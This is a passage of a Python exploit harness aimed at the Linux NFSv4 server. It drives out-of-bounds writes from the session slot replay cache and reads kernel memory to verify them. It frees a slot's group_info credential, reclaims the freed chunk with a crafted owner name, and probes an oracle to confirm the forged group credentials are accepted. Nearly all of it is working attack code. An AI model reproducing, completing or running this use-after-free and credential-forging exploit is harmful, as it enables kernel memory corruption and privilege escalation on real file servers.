              page1_frac=round(p1_ok / max(1, len(blob) - pend), 4),
              replay_stable=(blob2 is not None
                             and blob[:pend] == blob2[:pend]), rows=rows)
    log("[Q1] anchor %#x: %d successors, %d/%d fields exact, %d canonical gis "
        "(%d identity-exact), bytes %d/%d, page+1 %d/%d, stable=%s"
        % (ot, len(succ_offs), nfield_ok, nfield, canon, idok, nb_ok, nb,
           p1_ok, len(blob) - pend,
           blob2 is not None and blob[:pend] == blob2[:pend]))
    return out


# ---------------------------------------------------------------------- Q2
def q2(ch, kc, sid, amap):
    ot = TOP                                  # 0xF00 -> its successor 0xF60
    w = amap.at(ot)
    t = amap.at(ot + 0x60)
    if w is None or t is None:
        rec("q2", ok=False, why="top pair missing")
        return None
    snap0 = kc.read(amap.base, 0x2000)
    st1, q1_, tr1 = sweep_store(ch, sid, w, C2.build_arm(C2.ARM_DATALEN),
                                "q2arm1")
    time.sleep(0.05)
    snap1 = kc.read(amap.base, 0x2000)
    st2, q2_, tr2 = sweep_store(ch, sid, w,
                                tag_short_gi(C2.GROUP_INFO, 0xFFFFFFFF,
                                             0xFFFFFFFF), "q2arm2")
    time.sleep(0.05)
    snap2 = kc.read(amap.base, 0x2000)

    def fields(a):
        r = Z.parse_slot_bytes(kc.read(a, SLOT_SIZE))
        return dict(seqid=hx(r["seqid"]), status=hx(r["status"]),
                    datalen=r["datalen"], opcnt=r["opcnt"], flags=r["flags"],
                    gi=hx(r["gi"]))
    fld = dict(after1=dict(w=fields(amap.base + ot),
                           t=fields(amap.base + ot + 0x60)),
               after2=dict(w=fields(amap.base + ot),
                           t=fields(amap.base + ot + 0x60)))
    rec("q2_fields", **fld)
    ch.seqid[(sid, t)] = Z.MARKSEQ
    ch.armed_log.append(dict(sid=sid, w=w, t=t, succ=ch.succ_of(sid)))
    ch.armed = dict(sid=sid, w=w, t=t, status=None, seqid=Z.MARKSEQ)

    def span(a, b):
        idx = [i for i in range(len(a)) if a[i] != b[i]]
        pg = [i for i in idx if i < 0x1000]
        p1 = [i - 0x1000 for i in idx if i >= 0x1000]
        return dict(n=len(idx), page=(hx(min(pg)), hx(max(pg))) if pg else None,
                    page1=(hx(min(p1)), hx(max(p1))) if p1 else None,
                    page1_n=len(p1))
    rec("q2_stores", w=w, t=t, w_off=hx(ot), st1=st1, st2=st2, q1=hx(q1_),
        q2=hx(q2_), tried1=len(tr1), tried2=len(tr2),
        law_store1=[hx(ot + OOB), hx(ot + OOB + 100 - 1)],
        law_store2=[hx(ot + OOB), hx(ot + OOB + 88 - 1)],
        store1=span(snap0, snap1), store2=span(snap1, snap2))
    full, st, _r = replay_raw(ch, sid, t)
    if full is None:
        rec("q2_window", ok=False, why="no window", status=st)
        return None
    cal = calibrate(full, kc, amap.base, ot + 0x60)
    rec("q2_calib", **cal)
    blob = full[cal["shift"]:]
    pend = 0x1000 - ot - OOB
    own = kc.read(amap.base + ot + OOB, pend)
    p1 = kc.read(amap.base + 0x1000, 0x1000)
    own_ok = sum(1 for x, y in zip(blob[:pend], own) if x == y)
    p1_ok = sum(1 for x, y in zip(blob[pend:], p1) if x == y)
    pay1 = Z.store_payload(C2.build_arm(C2.ARM_DATALEN), Z.reply_status(64), 100)
    cut = 0x1000 - (ot + OOB)
    model_p1 = pay1[cut:] if len(pay1) > cut else b""
    now = kc.read(amap.base + 0x1000, max(1, len(model_p1)))
    alive = ch.cn.keepalive(ch.carrier)
    out = rec("q2_window", t_off=hx(ot + 0x60), toff=hx(ot + 0x60), pend=pend,
              blob=len(blob), page1_exposed=len(blob) - pend,
              page1_exact=p1_ok,
              page1_frac=round(p1_ok / max(1, len(blob) - pend), 6),
              own_tail=pend, own_tail_exact=own_ok, keepalive=alive,
              shift=cal["shift"])
    rec("q2_page1_content", n=len(model_p1),
        model_exact=sum(1 for x, y in zip(model_p1, now) if x == y),
        model_hex=model_p1.hex(), kcore_hex=now.hex())
    return out


# ---------------------------------------------------------------------- Q5
def q5_controls(ch, kc, sid, amap):
    ot = ANCHOR
    w, t = pair_for(ch, sid, amap, ot)
    o = ot + 0x300
    j = amap.at(o)
    if t is None or j is None:
        rec("q5", ok=False, why="anchor or control slot missing")
        return None
    G = kc.q(amap.base + o, SL_CRED + 0x08)
    uid, gid = ch.ident.uid(j), 0
    gids = ch.ident.gids(j)
    raw = kc.read(G, CN_SIZE)
    usage, ng = struct.unpack_from("<iI", raw, 0)
    kgids = list(struct.unpack_from("<%dI" % ch.ident.ngids, raw, 8))
    rec("q5_gi", idx=j, off=hx(o), gi=hx(G), usage=usage, ngroups=ng,
        gids_ok=kgids == gids, uid=uid, raw=raw.hex())
    out, _b = probe_oracle(ch, sid, w, t, G, uid, gid, gids, "o_pos")
    rec("q5_pos", expect=11002, verdict=out["status"] == Z.E_REPLAY_CACHE, **out)
    bad = list(gids)
    bad[3] ^= 1
    bad.sort()
    out, _b = probe_oracle(ch, sid, w, t, G, uid, gid, gids, "o_badgid",
                           rq=(uid, gid, bad))
    rec("q5_neg_gid", expect=10076,
        verdict=out["status"] == Z.E_FALSE_RETRY, **out)
    out, _b = probe_oracle(ch, sid, w, t, G, uid, gid, gids, "o_baduid",
                           rq=(uid + 1, gid, gids))
    rec("q5_neg_uid", expect=10076,
        verdict=out["status"] == Z.E_FALSE_RETRY, **out)
    out, _b = probe_oracle(ch, sid, w, t, G, uid, gid, gids, "o_badgidfield",
                           rq=(uid, gid + 1, gids))
    rec("q5_neg_gidfield", expect=10076,
        verdict=out["status"] == Z.E_FALSE_RETRY, **out)
    out, _b = probe_oracle(ch, sid, w, t, G, uid, gid, gids, "o_short",
                           rq=(uid, gid, gids[:7]))
    rec("q5_neg_short", expect=10076,
        verdict=out["status"] == Z.E_FALSE_RETRY, **out)
    # AUTH_NULL: the request cred has ngroups 0 -> tests "*(int *)(G+4) == 0"
    ap = arm_gi(ch, sid, w, t, G, 0xFFFFFFFF, 0xFFFFFFFF, "o_null_arm")
    st = ch.cn.sequence(sid, Z.MARKSEQ, 1, t, cred=None, label="o_null")[0]
    rec("q5_neg_authnull", expect=10076, status=st,
        match=(st == Z.E_REPLAY_CACHE), arm=ap)
    rec("q5_summary", oracle="groups_equal(request_cred, *(group_info*)G)")
    return True


# ---------------------------------------------------------------- Q3 and Q4
def owner_name(nonce, gids):
    """64-byte OPEN owner name: [0:4) nonce, [4:8) ngroups,
    [8:8+4*ngroups) the gid words -- exactly the window groups_equal compares."""
    nm = bytearray(CN_SIZE)
    nm[0:4] = struct.pack("<I", nonce & 0xFFFFFFFF)
    struct.pack_into("<I", nm, 4, len(gids))
    for k, g in enumerate(gids):
        struct.pack_into("<I", nm, 8 + 4 * k, g & 0xFFFFFFFF)
    return bytes(nm)


def q3q4(ch, kc, sid, amap):
    ot = ANCHOR
    w, t = pair_for(ch, sid, amap, ot)
    if t is None:
        rec("q3", ok=False, why="anchor not proven")
        return None
    # (the reclaim is an EXCHANGE_ID client-owner name: no grace, no OPEN)
    # ---- Q3: free the group_info of the successor slot at ot+0x120
    oj = ot + 0x120
    jf = amap.at(oj)
    G = kc.q(amap.base + oj, SL_CRED + 0x08)
    before = kc.read(G, CN_SIZE)
    pg_b = kc.page(G)
    rec("q3_target", idx=jf, off=hx(oj), gi=hx(G),
        usage=struct.unpack_from("<i", before, 0)[0],
        ngroups=struct.unpack_from("<I", before, 4)[0],
        gids_ok=list(struct.unpack_from("<%dI" % ch.ident.ngids, before, 8))
        == ch.ident.gids(jf), page=pg_b, raw=before.hex())
    st, q, tried = free_store(ch, sid, jf, "free1")
    time.sleep(0.05)
    after = kc.read(G, CN_SIZE)
    pg_a = kc.page(G)
    fp = struct.unpack_from("<Q", after, C64_FREEPTR)[0]
    changed = [i for i in range(CN_SIZE) if before[i] != after[i]]
    freed = bool(changed) and not kc.canon_dm(fp) and fp != 0
    rec("q3_free", idx=jf, off=hx(oj), gi=hx(G), status=st, seqid_used=hx(q),
        tried=tried, changed_offsets=[hx(x) for x in changed],
        freepointer=hx(fp), fp_canonical=kc.canon_dm(fp), freed=freed,
        inuse_before=pg_b["inuse"], inuse_after=pg_a["inuse"],
        raw_after=after.hex())
    rec("q3_alive", keepalive=ch.cn.keepalive(ch.carrier))
    if st != Z.E_OK:
        return False

    # ---- Q4: reclaim that chunk with a controlled 64-byte OPEN owner name
    gids = sorted(0x2A000000 + 0x1111 * k for k in range(14))
    uid, gid = 0x5151, 0x6161
    hit, nm = None, None
    for k in range(OPEN_BUDGET):
        nm = owner_name(0x54463200 | (k & 0xFF), gids)
        st_o, ost, sock_ = xid_name(ch, nm, label="reclaim")
        if sock_ is not None:
            sock_.close()
        time.sleep(0.02)
        cur = kc.read(G, CN_SIZE)
        eqb = sum(1 for x, y in zip(cur, nm) if x == y)
        if k == 0:
            rec("q4_first_alloc", xid_status=st_o, op_status=ost,
                eq_bytes=eqb, raw=cur.hex(), name=nm.hex())
        if eqb >= 60:
            hit = dict(opens=k + 1, eq_bytes=eqb, exact=cur == nm, st=st_o,
                       nonce=k)
            break
    cur = kc.read(G, CN_SIZE)
    rec("q4_reclaim", gi=hx(G), opens=(hit or {}).get("opens"), hit=hit,
        raw=cur.hex(), ngroups_at_4=struct.unpack_from("<I", cur, 4)[0],
        name_ok=struct.unpack_from("<I", cur, 4)[0] == len(gids),
        gids_ok=(list(struct.unpack_from("<%dI" % len(gids), cur, 8)) == gids))
    if hit is None:
        rec("q4_gate", skipped="no reclaim hit")
        return False
    out, _b = probe_oracle(ch, sid, w, t, G, uid, gid, gids, "o_gate")
    outn, _b = probe_oracle(ch, sid, w, t, G, uid, gid,
                            [g ^ 0x80000000 for g in gids], "o_gate_neg")
    rec("q4_gate", gi=hx(G), opens=hit["opens"], kcore_exact=(cur == nm),
        gate=out, gate_neg=outn,
        gate_ok=(out["status"] == Z.E_REPLAY_CACHE
                 and outn["status"] == Z.E_FALSE_RETRY))

    # ---- Q5 blindness: a nfsd4_conn at a known chunk, probed by the gate
    if CONNBLIND:
        oj2 = ot + 0x180
        jf2 = amap.at(oj2)
        G2 = kc.q(amap.base + oj2, SL_CRED + 0x08)
        st2, q2_, _tr = free_store(ch, sid, jf2, "free2")
        sock = Z.Transport(HOST, PORT, ch.stats, "blind")
        try:
            stc = sock.call(Z.compound(b"", [Z.op_sequence(sid, q2_ + 1, 0, jf2)]),
                            label="connseq")[0]
            time.sleep(0.05)
            raw2 = kc.read(G2, CN_SIZE)
            kind = ("conn" if (kc.canon_dm(kc.q(G2, 0x10))
                               and kc.q(G2, 0x38) in (1, 3)) else "other")
            gates = []
            for n in (0, 1, 14):
                ap = arm_gi(ch, sid, w, t, G2, uid, gid, "o_blind%d" % n)
                stg = ch.cn.sequence(sid, Z.MARKSEQ, 1, t,
                                     cred=cred_unix(uid, gid, gids[:n]),
                                     label="o_blind%d" % n)[0]
                gates.append(dict(ngids=n, status=stg, arm=ap))
            rec("q5_conn_blind", gi=hx(G2), off=hx(oj2), freed_status=st2,
                conn_seq_status=stc, kind=kind, raw=raw2.hex(),
                word_at_4=struct.unpack_from("<I", raw2, 4)[0],
                cb=hx(kc.q(G2, 0x28)), xp=hx(kc.q(G2, 0x10)),
                ses=hx(kc.q(G2, 0x30)), gate=gates,
                gate_blind=all(g["status"] != Z.E_REPLAY_CACHE for g in gates))
        finally:
            sock.close()
    return True


if __name__ == "__main__":
    sys.exit(main())
